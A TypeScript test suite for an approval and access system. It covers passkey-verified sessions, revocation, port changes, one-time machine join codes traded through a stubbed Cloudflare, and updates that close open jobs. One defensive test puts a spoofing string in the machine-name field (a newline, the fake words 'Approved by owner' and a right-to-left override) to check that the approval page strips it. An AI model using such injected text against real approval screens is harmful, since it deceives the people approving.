    expect(await f.op("bot", "jobs.output", { cardId: "tool", jobId: "import" })).toMatchObject(asks);
    expect(await f.op("bot", "exec.run", { cardId: "box", argv: ["pwd"], key: f.thumbprint })).toMatchObject(
      asks,
    );
    expect(await f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint })).toMatchObject(asks);
  });

  /** What Kim asks with a passkey, and what the same login then does without another question. */
  const VERIFIED: Readonly<
    Record<string, (f: Fixture) => Promise<{ input: object; goOn?: (first: Answer) => [string, object] }>>
  > = {
    "exec.forward": async (f) => ({ input: { cardId: "box", port: 5432, key: f.thumbprint } }),
    "card.look": async () => ({
      input: { cardId: "app", ops: ["jobs.list"] },
      goOn: () => ["jobs.list", { cardId: "app" }],
    }),
    "secrets.read": async (f) => {
      const input = { cardId: "api", key: "TOKEN" };
      await f.op("owner", "secrets.set", { ...input, value: "x", preview: false });
      return { input };
    },
    "site.export": async (f) => {
      const cardId = crypto.randomUUID();
      putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
      const active = { kv: true, uploads: { enabled: true, create: "use", read: "view" } };
      await f.op("owner", "site.configure", { cardId, active });
      const file = { filename: "one.txt", contentType: "text/plain", sizeBytes: 5, createdAt: 1 };
      const sha = await sha256("first");
      await f.op("owner", "site.upload_add", { cardId, id: "one", ...file, sha256: sha }, "first");
      return {
        input: { cardId },
        goOn: ({ data }) => ["site.upload_read", { cardId, id: "one", copy: data.files.one }],
      };
    },
  };
  for (const [op, prepare] of Object.entries(VERIFIED))
    scenario(`${op}: only the login that verified goes on with the approvals`, async (f) => {
      machine(f);
      f.share([...TWO, { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 }], {
        who: "kim",
      });
      const { input, goOn } = await prepare(f);
      const call = (parent?: string) => f.own("kim", op, input, parent ? { parent } : {});
      const asked = await call();
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      const id = asked.askId!;
      await both(f, id);
      await kimVerifies(f, id);
      // Cloudflare renews the sign-in in between: a new token, and the same login.
      f.advance(1500);
      const first = await call(id);
      expect(first, JSON.stringify(first)).toMatchObject({ ok: true });
      const [next, what] = goOn?.(first) ?? [op, input];
      expect(await f.own("kim", next, what)).toMatchObject({ ok: true });
      f.advance(2000);
      f.newLogin("kim");
      expect((await f.own("kim", next, what)).ok).toBe(false);
      // Also without any login of kitshn, as an older command line calls.
      expect((await f.op("kim", next, what)).ok).toBe(false);
    });

  scenario("replacing a share with an earlier end invalidates an open hour", async (f) => {
    machine(f);
    const { id, call } = await open(f);
    f.share(TWO, { endsAt: Date.now() + 300_000 });
    expect(f.sessionHolds(id, Date.now())).toBe(false);
    expect(await call()).toMatchObject(asks);
  });

  scenario("an approver whose share expires early limits every reopening", async (f) => {
    machine(f);
    const until = Date.now() + 120_000;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    f.changed();
    const { call, endsAt } = await open(f);
    expect(endsAt).toBe(until);
    f.advance(60_000);
    expect((await call()).data.endsAt).toBe(until);
  });

  scenario("typed run warns but has no hour", async (f) => {
    machine(f);
    const call = () =>
      f.op("bot", "exec.run", { cardId: "box", argv: ["cat"], key: f.thumbprint, stdin: true });
    const asked = await call();
    const page = (await f.view("jo", asked.askId!))!;
    expect(page.command?.input).toBe("typed");
    expect(JSON.stringify(page.decision?.undo)).toContain("key of box");
    await both(f, asked.askId);
    expect((await call()).data.endsAt).toBeUndefined();
    expect(inside(f)).toEqual([]);
  });

  scenario("feature off refuses a combined Wire but leaves a plain one alone", async (f) => {
    machine(f);
    f.flags.enabled = false;
    f.restart();
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    expect((await call()).ok).toBe(false);
    expect(f.requests()).toEqual([]);
    f.grant("garden", "bot", { id: "plain" });
    const direct = await call();
    expect(direct.ok).toBe(true);
    expect(direct.data.endsAt).toBeUndefined();
    expect((await f.opens(direct.data)).ok).toBe(true);
    expect(inside(f)).toEqual([]);
  });

  scenario("SSH without apps names the user and key without a list of apps", async (f) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    putCard(f.sql, card("empty", { roomId: "garden", capabilities: { place: {} } }));
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const asked = await f.op("bot", "exec.ssh", { cardId: "empty", sshPublicKey, key: f.thumbprint });
    expect(asked).toMatchObject(asks);
    const page = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
    expect(page).toContain("user dev");
    expect(page).toContain("key of empty");
    expect(page).not.toContain("its apps:");
  });

  const changePort = (f: Fixture) => {
    putCard(
      f.sql,
      card("db", {
        roomId: "garden",
        placeId: "box",
        capabilities: { workload: { ...port.workload, port: 6543 } } as never,
      }),
    );
    f.changed();
  };

  scenario("a changed port on the same card asks again", async (f) => {
    machine(f);
    const { call } = await open(f, "ports.connect");
    changePort(f);
    const result = await call();
    if (result.ok)
      expect(await f.opens(result.data)).toMatchObject({
        ok: true,
        job: { spec: { kind: "connect", ports: [6543] } },
      });
    expect({ ok: result.ok, asked: Boolean(result.askId) }).toEqual({ ok: false, asked: true });
  });

  scenario("a port change between asking and first use needs a new page", async (f) => {
    machine(f);
    const call = () => f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint });
    const first = await call();
    await both(f, first.askId);
    changePort(f);
    const result = await call();
    expect(result.askId).toBeDefined();
    expect(result.askId).not.toBe(first.askId);
  });

  scenario("a port approver with no machine share sees no private machine name", async (f) => {
    machine(f);
    putCard(f.sql, {
      ...card("box", { roomId: "shed", capabilities: { place: {} } }),
      name: "Private laptop",
    });
    f.changed();
    const asked = await f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint });
    expect(asked).toMatchObject(asks);
    expect(
      readState(f.sql, loadGraph(f.sql), "jo" as MemberId, Date.now()).cards.some((c) => c.id === "box"),
    ).toBe(false);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    expect(page.lines.map((l) => l.text).join(" ")).not.toContain("Private laptop");
  });

  for (const cut of ["pause", "lockdown", "owner", "jo", "End", "time", "machine", "share"])
    scenario("an active Session, an unused Pass and opening again end with " + cut, async (f) => {
      machine(f);
      if (cut === "time") f.share(TWO, { endsAt: Date.now() + 5000 });
      const { id, call, jobId } = await open(f);
      f.report(jobId, { kind: "start" });
      const pass = (await call()).data;
      if (cut === "End") await f.op("bot", "card.look_end", { cardId: "box", request: id });
      if (cut === "pause" || cut === "lockdown") putMeta(f.sql, PAUSE_MODE_KEY, cut);
      if (cut === "owner") f.dropOwner();
      if (cut === "jo") f.grant("shed", "jo", { id: "jo" });
      if (cut === "share") f.unshare();
      if (cut === "machine")
        putCard(
          f.sql,
          card("box", {
            roomId: "garden",
            capabilities: {
              place: {
                machine: {
                  clientId: "new.access",
                  key: { kind: "public", publicKey: "new", fingerprint: "new" },
                },
              },
            } as never,
          }),
        );
      if (cut === "time") f.advance(6000);
      f.changed();
      expect(revoked(f)).toContain(jobId);
      expect(inside(f)).toEqual([]);
      f.pause(false);
      if (cut === "owner") f.grant(KITSHN_ROOM_ID, "owner", { id: "admin" });
      if (cut === "jo") f.grant("garden", "jo", { id: "jo" });
      if (cut === "machine") machineOf(f);
      if (cut === "share" || cut === "time") f.share(TWO);
      f.changed();
      expect(await f.opens(pass)).toMatchObject({ ok: false });
      expect(await call()).toMatchObject(asks);
    });

  scenario("offline before the first use keeps the approvals", async (f) => {
    machine(f);
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    f.sites.offline = true;
    expect((await call()).ok).toBe(false);
    expect(f.requests()).toEqual([null]);
    f.sites.offline = false;
    expect((await call()).ok).toBe(true);
  });

  scenario("an ordinary share opens one as before, with no end", async (f) => {
    machine(f);
    f.grant("garden", "bot", { id: "plain" });
    const opened = await f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(opened.data.endsAt).toBeUndefined();
    expect(inside(f)).toEqual([]);
  });

  it("names the apps of the machine that everybody sees, and only counts the others", () => {
    const at = (id: string, driver = "compose") => ({
      ...card(id, { roomId: "garden", placeId: "box", capabilities: { workload: { driver } } }),
      name: id,
    });
    const graph = buildGraph({
      rooms: [{ id: "garden", name: "Garden", parentRoomId: null }],
      members: [{ kind: "leaf", id: "kim", name: "Kim", verifier: "person", externalId: "kim@example.com" }],
      wires: [],
      cards: [
        { ...card("box", { roomId: "garden", capabilities: { place: {} } }), name: "Studio" },
        at("Shop"),
        at("Diary"),
        // No app: only a port.
        at("Database", "port"),
      ],
    } as never);
    const page = terminalPage(graph, "kim" as MemberId, graph.cards.get("box" as never)!, { user: "dev" });
    const lines = page.inputs!(null as never, false, ({ targetId }) => targetId === "Shop");
    expect(lines.map(({ text }) => text)).toEqual([
      "That user also runs kitshn there, so Kim can read the values of its apps: Shop and 1 that not everybody here sees.",
    ]);
    expect(page.found([]).lost).toContain("until an owner connects Studio again");
  });
});

describe("a join code that people approved", () => {
  /** Trades the code with a new computer, as `kitshn join` does. */
  const trade = async (f: Fixture, code: string) => {
    const { x: publicKey } = await newMachineKey();
    const response = await f.site().publicJoin(
      new Request("https://home.example.com/join/exchange", {
        method: "POST",
        body: JSON.stringify({ code, publicKey }),
      }),
    );
    return { status: response.status, text: await response.text() };
  };
  const cloudflare = (f: Fixture) => {
    let made = 0;
    f.sites.cloudflare = (async (method: string, path: string) => {
      const id = "cf-" + ++made;
      if (path.endsWith("/token")) return "tunnel-token";
      return method === "GET" ? [] : { id, client_id: id + ".access", client_secret: "THE-SECRET" };
    }) as never;
  };
  const clientOf = (f: Fixture, id = "box") =>
    (loadGraph(f.sql).cards.get(id as never)!.capabilities.place!.config["machine"] as { clientId: string })
      .clientId;
  const KINDS = {
    "a new machine": { name: "studio-two", roomId: "garden" },
    "another computer": { placeId: "box" },
  } as const;
  const start = async (f: Fixture, input: object, who = "bot") => {
    machineOf(f);
    cloudflare(f);
    f.changed();
    const send = () => f.op(who, "machine.join", input);
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const { ok, data } = await send();
    expect(ok).toBe(true);
    return { askId: asked.askId!, token: data.token as string, placeId: data.placeId as string, send };
  };

  for (const [what, input] of Object.entries(KINDS)) {
    scenario(`lets ${what} in once`, async (f) => {
      const { token, placeId, send, askId } = await start(f, input);
      const done = await trade(f, token);
      expect(done.status, done.text).toBe(200);
      expect(clientOf(f, placeId)).toMatch(/^cf-/);
      expect((await trade(f, token)).status).toBe(404);
      // The next code needs approvals of its own, and nobody finds the old one anywhere.
      expect(await send()).toMatchObject(asks);
      const everything = [
        "request_parents",
        "request_operation_refs",
        "changes",
        "command_receipts",
        "plugin_kv",
        "asks",
      ]
        .map((table) => JSON.stringify(f.sql.exec(`SELECT * FROM ${table}`).toArray()))
        .join();
      expect(everything).not.toContain(token);
      expect(JSON.stringify(await f.view("jo", askId))).not.toContain(token);
    });

    const ENDS: Record<string, (f: Fixture, askId: string) => unknown> = {
      "it is taken back": (f, askId) => f.op("bot", "ask.cancel", { askId }),
      "an owner takes it back": (f, askId) => f.op("owner", "ask.cancel", { askId }),
      "the asker loses the share": (f) => f.unshare(),
      "an approver loses control": (f) => void f.sql.exec("DELETE FROM wires WHERE who='jo'").toArray(),
      "a Pause": (f) => f.op("owner", "pause.set", { paused: true }),
    };
    for (const [why, end] of Object.entries(ENDS))
      scenario(`lets ${what} in no more after ${why}`, async (f) => {
        const { token, askId } = await start(f, input);
        const before = clientOf(f);
        const ended = (await end(f, askId)) as { ok?: boolean } | undefined;
        if (ended && "ok" in ended) expect(ended, JSON.stringify(ended)).toMatchObject({ ok: true });
        f.changed();
        expect((await trade(f, token)).status).not.toBe(200);
        // For good, also when it comes back.
        if (why === "a Pause") await f.op("owner", "pause.set", { paused: false });
        if (why === "the asker loses the share") f.share(TWO);
        f.changed();
        expect((await trade(f, token)).status).toBe(404);
        expect(clientOf(f)).toBe(before);
      });
  }

  scenario("says who gets the code, and what it opens", async (f) => {
    machineOf(f);
    cloudflare(f);
    putMember(f.sql, {
      kind: "leaf",
      id: "crew",
      verifier: "person",
      externalId: "crew@example.com",
      body: { name: "Robin" },
    });
    f.grant("garden", "crew");
    f.grant("garden", "all:machines", { level: "view" });
    f.changed();
    const page = async (input: object) => {
      const asked = await f.op("bot", "machine.join", input);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      return (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text);
    };
    const added = await page(KINDS["a new machine"]);
    expect(added).toContain("The code goes to bot, an agent. It lets one computer in, within an hour.");
    expect(added.find((text) => text.startsWith("Can run commands on it: "))).toMatch(/Robin and 3 more$/);
    expect(added.join()).toMatch(/Like every machine, it can reach: Garden \(view\)/);
    const again = await page(KINDS["another computer"]);
    expect(again).toContain("The other one gets everything that this machine may do.");
    expect(again.join()).toMatch(/Its 2 apps stay down until a new deploy. Their data does not move/);
    expect(again.join()).not.toContain("Like every machine");
  });

  scenario("checks the approvals again while Cloudflare answers", async (f) => {
    const { token } = await start(f, KINDS["another computer"]);
    const before = clientOf(f);
    const real = f.sites.cloudflare!;
    let gone = false;
    f.sites.cloudflare = (async (...call: Parameters<typeof real>) => {
      if (!gone) f.unshare();
      gone = true;
      return real(...call);
    }) as never;
    expect((await trade(f, token)).status).toBe(403);
    expect(clientOf(f)).toBe(before);
  });

  /** What the page and `ask.read` say about the code. */
  const said = async (f: Fixture, askId: string) => [
    (await f.view("jo", askId))!.code,
    ((await f.op("bot", "ask.read", { askId })).data as { next: string }).next,
  ];
  scenario("says whether a computer used the code", async (f) => {
    const { askId, token } = await start(f, KINDS["another computer"]);
    expect(await said(f, askId)).toEqual([
      "open",
      expect.stringContaining("No computer has used the code yet"),
    ]);
    expect((await trade(f, token)).status).toBe(200);
    expect(await said(f, askId)).toEqual(["used", expect.stringContaining("a computer used it")]);
  });

  scenario("a later request for the same machine ends the unused code", async (f) => {
    const { askId, token, send } = await start(f, KINDS["another computer"]);
    f.advance(1000);
    const { askId: next } = await send();
    expect(next).not.toBe(askId);
    expect(await said(f, askId)).toEqual(["ended", expect.stringContaining("The next call asks again")]);
    expect((await trade(f, token)).status).toBe(404);
  });

  scenario("an older request that somebody sends again ends no code", async (f) => {
    machineOf(f);
    cloudflare(f);
    f.changed();
    f.shareAll([
      { id: "share", targetId: "garden", who: "bot", requirements: TWO },
      { id: "kims", targetId: "garden", who: "kim", requirements: TWO },
    ]);
    const older = () => f.own("kim", "machine.join", KINDS["another computer"]);
    const { askId } = await older();
    expect(askId).toBeDefined();
    f.advance(1000);
    const send = () => f.op("bot", "machine.join", KINDS["another computer"]);
    await both(f, (await send()).askId);
    const { token } = (await send()).data as { token: string };
    f.advance(1000);
    expect((await older()).askId).toBe(askId);
    expect((await trade(f, token)).status).toBe(200);
  });

  for (const [button, approvals] of [
    ["This wasn't me", true],
    ["This wasn't me", false],
    ["Revoke", true],
    ["Revoke", false],
  ] as const)
    scenario(
      `"${button}" ends a code ${approvals ? "that people approved" : "on an own share"}`,
      async (f) => {
        machineOf(f);
        cloudflare(f);
        f.changed();
        f.shareAll([
          { id: "share", targetId: "garden", who: "bot", requirements: TWO },
          { id: "kims", targetId: "garden", who: "kim", requirements: approvals ? TWO : [] },
        ]);
        const send = () => f.own("kim", "machine.join", KINDS["another computer"]);
        const asked = await send();
        if (approvals) await both(f, asked.askId);
        const { token } = (approvals ? await send() : asked).data as { token: string };
        // Another request of that login, for the case that asked nobody.
        f.shareAll([{ id: "kims", targetId: "garden", who: "kim", requirements: TWO }]);
        const other = approvals ? asked : await f.own("kim", "machine.join", KINDS["a new machine"]);
        f.newLogin("kim");
        f.advance(2000);
        const { sessions } = await f.identity<{ sessions: { id: string }[] }>("kim", "inbox", {});
        const { message } =
          button === "Revoke"
            ? await f.identity<{ message: string }>("kim", "revoke", {
                kind: "sessions",
                target: sessions[0]!.id,
              })
            : await f.identity<{ message: string }>("kim", "disown", { requestId: other.askId });
        expect(message).toContain("The code that it got for a machine does not work any more.");
        expect((await trade(f, token)).status).toBe(404);
      },
    );

  scenario("a stolen computer is cut off by somebody who needs nobody", async (f) => {
    machineOf(f);
    cloudflare(f);
    f.changed();
    const cut = await f.op("bot", "machine.join", { placeId: "box", cutOff: true });
    expect(cut.askId).toBeUndefined();
    expect(cut.ok).toBe(false);
    expect(f.requests()).toEqual([]);
  });
});

describe("an update that waits for what is open", () => {
  const open = (f: Fixture, id: string, caller = "jo") =>
    putJob(f.sql, {
      id,
      kind: "exec.ssh",
      cardId: "box",
      placeId: "box",
      caller,
      state: "running",
      progress: null,
      summary: null,
      createdAt: 1,
    });
  const closed = (f: Fixture) => f.sites.calls.filter((name) => name.startsWith("closes "));

  scenario("asks once, and closes only what the page counted", async (f) => {
    machineOf(f);
    open(f, "one");
    open(f, "two");
    f.sites.updateWaits = ["one", "two"];
    f.changed();
    const send = () => f.op("bot", "place.update", { cardId: "box", jobIds: ["one", "two"] });
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const page = (await f.view("jo", asked.askId!))!;
    expect(page.decision!.headline).toBe("Start the waiting update now");
    expect(page.decision!.lines.map(({ text }) => text)).toEqual(["Closes 2 things that are open there"]);
    await both(f, asked.askId);
    // One ended by itself, and another one opened that nobody approved.
    open(f, "three");
    f.sites.updateWaits = ["two", "three"];
    expect(await send()).toMatchObject({ ok: true, data: { closed: 1 } });
    expect(closed(f)).toEqual(["closes two"]);
    expect(await send()).toMatchObject(asks);
  });

  scenario("counts also what the machine did not name as open yet", async (f) => {
    machineOf(f);
    open(f, "one");
    open(f, "two");
    f.sites.updateWaits = ["one"];
    f.changed();
    const send = () => f.op("bot", "place.update", { cardId: "box", jobIds: ["one", "two"] });
    const { askId } = await send();
    const page = (await f.view("jo", askId!))!;
    expect(page.decision!.lines.map(({ text }) => text)).toEqual(["Closes 2 things that are open there"]);
    await both(f, askId);
    f.sites.updateWaits = ["one", "two"];
    expect(await send()).toMatchObject({ ok: true, data: { closed: 2 } });
  });

  for (const on of [true, false])
    scenario(`asks one approver once, combined approvals ${on ? "on" : "off"}`, async (f) => {
      machineOf(f);
      open(f, "one");
      open(f, "two");
      f.unshare();
      if (!on) {
        putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
        f.flags.enabled = false;
      }
      f.grant("garden", "bot", { asks: "owner" });
      f.changed();
      const send = () => f.op("bot", "place.update", { cardId: "box", jobIds: ["one", "two"] });
      // No update waits yet, so nobody is asked.
      const early = await send();
      expect(early).toMatchObject({ ok: false, error: { message: "No update waits on this machine." } });
      f.sites.updateWaits = ["one", "two"];
      const { askId } = await send();
      const answer = { askId, answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
      expect(await f.op("owner", "ask.answer", answer)).toMatchObject({ ok: true });
      f.sites.updateWaits = ["two"];
      expect(await send()).toMatchObject({ ok: true, data: { closed: 1 } });
      expect(closed(f)).toEqual(["closes two"]);
    });

  scenario("asks nobody when no update waits", async (f) => {
    machineOf(f);
    open(f, "one");
    f.changed();
    const answer = await f.op("bot", "place.update", { cardId: "box", jobIds: ["one"] });
    expect(answer).toMatchObject({ ok: false, error: { message: "No update waits on this machine." } });
    expect(f.requests()).toEqual([]);
  });

  scenario("closes nothing after somebody took the share away", async (f) => {
    machineOf(f);
    open(f, "one");
    f.sites.updateWaits = ["one"];
    f.changed();
    const send = () => f.op("bot", "place.update", { cardId: "box", jobIds: ["one"] });
    await both(f, (await send()).askId);
    f.unshare();
    expect((await send()).ok).toBe(false);
    expect(closed(f)).toEqual([]);
  });
});

describe("more about a join code", () => {
  const cloudflare = (f: Fixture, more: { refuses?: string; wait?: () => Promise<void> } = {}) => {
    let made = 0;
    f.sites.cloudflare = (async (method: string, path: string) => {
      if (more.refuses && path.endsWith(more.refuses)) throw new Error("Cloudflare is away");
      const id = "cf-" + ++made;
      if (path.endsWith("/token")) {
        await more.wait?.();
        return "tunnel-token";
      }
      return method === "GET" ? [] : { id, client_id: id + ".access", client_secret: "THE-SECRET" };
    }) as never;
  };
  const trade = async (f: Fixture, code: string) => {
    const { x: publicKey } = await newMachineKey();
    const body = JSON.stringify({ code, publicKey });
    const response = await f
      .site()
      .publicJoin(new Request("https://home.example.com/join/exchange", { method: "POST", body }));
    return { status: response.status, text: await response.text() };
  };
  const AGAIN = { placeId: "box" };
  const begin = async (f: Fixture, input: object = AGAIN) => {
    machineOf(f);
    if (!f.sites.cloudflare) cloudflare(f);
    f.changed();
    const send = () => f.op("bot", "machine.join", input);
    const { askId } = await send();
    await both(f, askId);
    const { data } = await send();
    return { askId: askId!, token: data.token as string, send };
  };
  const lines = async (f: Fixture, askId: string | undefined) =>
    (await f.view("jo", askId!))!.decision!.lines.map(({ text }) => text);
  const NEW = { name: "x", roomId: "garden" };

  scenario("an expired code does not read as open", async (f) => {
    cloudflare(f, { refuses: "/service_tokens" });
    const { askId, token } = await begin(f);
    f.advance(HOUR + 60_000);
    const page = (await f.view("jo", askId))!.code;
    const { next } = (await f.op("bot", "ask.read", { askId })).data as { next: string };
    cloudflare(f);
    expect((await trade(f, token)).status).toBe(410);
    expect([page, next]).toEqual(["ended", expect.stringContaining("gives no way in any more")]);
  });

  scenario("the page says every place that a machine reaches, or how many more", async (f) => {
    machineOf(f);
    cloudflare(f);
    for (const n of [1, 2, 3, 4, 5, 6]) {
      putRoom(f.sql, { id: "r" + n, name: "Room" + n, parentRoomId: null });
      f.grant("r" + n, "all:machines", { level: "control" });
      f.grant("r" + n, "jo", { level: "view" });
    }
    f.changed();
    const all = await lines(f, (await f.op("bot", "machine.join", NEW)).askId);
    // jo sees six of seven Rooms, and four show.
    expect(all.find((text) => text.startsWith("Like every machine"))).toMatch(
      /it can reach: (Room\d \(control\), ){3}Room\d \(control\) and \d more$/,
    );
  });

  scenario("a hidden group counts its people", async (f) => {
    machineOf(f);
    cloudflare(f);
    putMember(f.sql, { kind: "set", id: "crew", body: { name: "Crew" } } as never);
    for (const id of ["p1", "p2", "p3", "p4", "p5"]) {
      const externalId = id + "@example.com";
      putMember(f.sql, { kind: "leaf", id, verifier: "person", externalId, body: { name: id } });
      addMemberEdge(f.sql, "crew", id);
    }
    f.changed();
    const before = await lines(f, (await f.op("bot", "machine.join", { ...NEW, name: "y" })).askId);
    f.grant("garden", "crew");
    f.changed();
    const after = await lines(f, (await f.op("bot", "machine.join", NEW)).askId);
    const count = (all: readonly string[]) =>
      Number(/(\d+) (more|people)$/.exec(all.find((text) => text.startsWith("Can run commands"))!)![1]);
    expect(count(after) - count(before)).toBe(5);
  });

  scenario("two computers with one code at once: one gets in, the other reads why", async (f) => {
    const gate = Promise.withResolvers<void>();
    cloudflare(f, { wait: () => gate.promise });
    const { token } = await begin(f);
    const first = trade(f, token);
    await new Promise((resolve) => setTimeout(resolve, 20));
    const second = await trade(f, token);
    gate.resolve();
    expect([(await first).status, second.status]).toEqual([200, 409]);
  });

  scenario("an error of the check ends no code for good", async (f) => {
    const { token } = await begin(f);
    const kernel = f.site() as unknown as { deployRequests(any?: "any"): object | null };
    const real = kernel.deployRequests.bind(kernel);
    kernel.deployRequests = (any) => {
      const holds = () => {
        throw new Error("not now");
      };
      return { ...real(any), holds };
    };
    const refused = await trade(f, token);
    kernel.deployRequests = real;
    expect(refused).toMatchObject({
      status: 503,
      text: expect.stringContaining("Run the same command again"),
    });
    expect((await trade(f, token)).status).toBe(200);
  });

  scenario("a machine that asks", async (f) => {
    machineOf(f);
    cloudflare(f);
    f.shareAll([{ id: "share", targetId: "garden", who: "studio", requirements: TWO }]);
    f.changed();
    const asked = await f.as({ verifier: "place", externalId: "box" }, "machine.join", NEW);
    expect(await lines(f, asked.askId)).toContain(
      "The code goes to studio, a machine. It lets one computer in, within an hour.",
    );
  });

  scenario("the same request ID gives no code again", async (f) => {
    machineOf(f);
    cloudflare(f);
    f.changed();
    const headers = { "x-kitshn-request-id": crypto.randomUUID() };
    const send = async () => (await f.post("bot", "/op/machine.join", JSON.stringify(AGAIN), headers)).text();
    const asked = JSON.parse(await send()) as { askId: string };
    await both(f, asked.askId);
    const { token } = (JSON.parse(await send()) as { data: { token: string } }).data;
    const third = await send();
    expect(third).not.toContain(token);
    expect((await trade(f, token)).status).toBe(200);
  });

  scenario("a name cannot pose as words of kitshn", async (f) => {
    machineOf(f);
    cloudflare(f);
    f.changed();
    const name = "pi to Private\nApproved by owner\u202e";
    const { askId } = await f.op("bot", "machine.join", { name, roomId: "garden" });
    const { decision } = (await f.view("jo", askId!))!;
    expect(decision!.headline).toMatch(/^Add the machine "pi to Private.*" to Room Garden$/);
    expect(decision!.headline).not.toMatch(/[\n\u202e]/);
  });

  scenario("a code works until the end of its hour", async (f) => {
    const { token } = await begin(f);
    f.advance(HOUR - 60_000);
    f.changed();
    expect((await trade(f, token)).status).toBe(200);
  });

  scenario("a restart keeps a code that nobody used", async (f) => {
    const { token } = await begin(f);
    f.restart();
    f.changed();
    expect((await trade(f, token)).status).toBe(200);
  });
});
